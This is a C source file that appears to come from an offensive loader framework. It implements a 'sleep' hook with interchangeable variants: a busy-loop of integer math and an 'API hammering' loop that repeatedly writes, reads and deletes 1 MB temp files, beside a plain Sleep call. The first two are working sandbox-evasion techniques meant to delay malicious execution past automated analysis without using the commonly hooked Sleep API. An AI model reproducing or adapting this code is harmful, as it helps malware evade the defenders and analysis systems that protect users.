#include "windows.h"
#include "config.h"
#include "arsenal/sleep.h"
#include "hook_context.h"
#include "lib/log.h"
#include "lib/result.h"
#include "lib/hooks.h"
#include "lib/cstdlib.h"

#if SLEEP == SLEEP_MATH

static unsigned long long isqrt_u64(unsigned long long x) {
    unsigned long long res = 0;
    unsigned long long bit = 1ULL << 62;

    while (bit > x) bit >>= 2;

    while (bit != 0) {
        if (x >= res + bit) {
            x -= res + bit;
            res = (res >> 1) + bit;
        } else {
            res >>= 1;
        }
        bit >>= 2;
    }

    return res;
}

static unsigned long long math_sleep(unsigned long long n) {
    unsigned long long x = 123456789ULL;
    unsigned long long y = 987654321ULL;
    unsigned long long z = 555555555ULL;
    unsigned long long acc = 0;

    for (unsigned long long i = 1; i <= n; i++) {
        for (unsigned long long j = 1; j <= 200; j++) {
            unsigned long long a = (x % (j + 17)) + 1;
            unsigned long long b = (y % (i + j + 23)) + 1;
            unsigned long long c = (z % (j + 31)) + 1;

            x = (x * 6364136223846793005ULL + a) % 1000000007ULL;
            y = (y + (x % b) + j) / ((j % 97ULL) + 1ULL);
            z = (z * c + (x / ((j % 29ULL) + 1ULL))) % 1000000009ULL;

            unsigned long long r1 = isqrt_u64(x * (a + 1) + z + j);
            unsigned long long r2 = isqrt_u64(y * (c + 3) + x + i);

            acc += (r1 % 1009ULL) * (r2 % 917ULL);
            acc ^= (x % 12345ULL) * (z % 6789ULL) + (y % 54321ULL);

            x ^= acc + r1;
            y += acc / ((a % 7ULL) + 1ULL);
            z ^= r2 + (acc % ((c % 19ULL) + 1ULL));
        }
    }

    return x ^ y ^ z ^ acc;
}

Result xSleep(unsigned long long n) {
    unsigned long long ret = math_sleep(10 * n);
    n = n + ret;
    return RESULT_OK;
}

#elif SLEEP == SLEEP_APIHAMMER

int RandomCompileTimeSeed(void) { return '0' * -40271 + __TIME__[7] * 1 + __TIME__[6] * 10 + __TIME__[4] * 60 + __TIME__[3] * 600 + __TIME__[1] * 3600 + __TIME__[0] * 36000; }

unsigned int GenerateRandomInt() {
    static unsigned int state = 21512512;
    if (state == 21512512) state = RandomCompileTimeSeed();
    state ^= state << 17;
    state ^= state >> 13;
    state ^= state << 5;
    return state;
}

#define TMPFILE L"TempAS1231.tmp"
Result xSleep(unsigned long long n) {
    WCHAR szPath[MAX_PATH * 2], szTmpPath[MAX_PATH];
    HANDLE hRFile = INVALID_HANDLE_VALUE, hWFile = INVALID_HANDLE_VALUE;

    DWORD dwNumberOfBytesRead = 0, dwNumberOfBytesWritten = 0;

    PBYTE pRandBuffer = NULL;
    SIZE_T sBufferSize = 0xFFFFF;  // 1048575 byte

    INT Random = 0;

    if (!GetTempPathW(MAX_PATH, szTmpPath)) {
        return RESULT_WINAPI("GetTempPathW");
    }

    wstr_cat(szPath, szTmpPath, TMPFILE);

    for (SIZE_T i = 0; i < n * 50; i++) {
        if ((hWFile = CreateFileW(szPath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_TEMPORARY, NULL)) == INVALID_HANDLE_VALUE) {
            return RESULT_WINAPI("CreateFileW");
        }

        pRandBuffer = HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, sBufferSize);
        Random = (GenerateRandomInt() % 5) + 60;
        mem_set(pRandBuffer, Random, sBufferSize);

        if (!WriteFile(hWFile, pRandBuffer, (DWORD)sBufferSize, &dwNumberOfBytesWritten, NULL) || dwNumberOfBytesWritten != sBufferSize) {
            return RESULT_WINAPI("WriteFile");
        }

        RtlZeroMemory(pRandBuffer, sBufferSize);
        CloseHandle(hWFile);

        if ((hRFile = CreateFileW(szPath, GENERIC_READ, 0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_TEMPORARY | FILE_FLAG_DELETE_ON_CLOSE, NULL)) == INVALID_HANDLE_VALUE) {
            return RESULT_WINAPI("CreateFileW");
        }

        if (!ReadFile(hRFile, pRandBuffer, (DWORD)sBufferSize, &dwNumberOfBytesRead, NULL) || dwNumberOfBytesRead != sBufferSize) {
            return RESULT_WINAPI("ReadFile");
        }

        RtlZeroMemory(pRandBuffer, sBufferSize);
        HeapFree(GetProcessHeap(), 0, pRandBuffer);

        CloseHandle(hRFile);
    }

    return RESULT_OK;
}

#elif SLEEP == SLEEP_NONE

Result xSleep(unsigned long long n) {
    Sleep((DWORD)n);
    return RESULT_OK;
}

#endif

Result sleep_hook(const HookContext *ctx) { return xSleep(SLEEP_AMOUNT); }
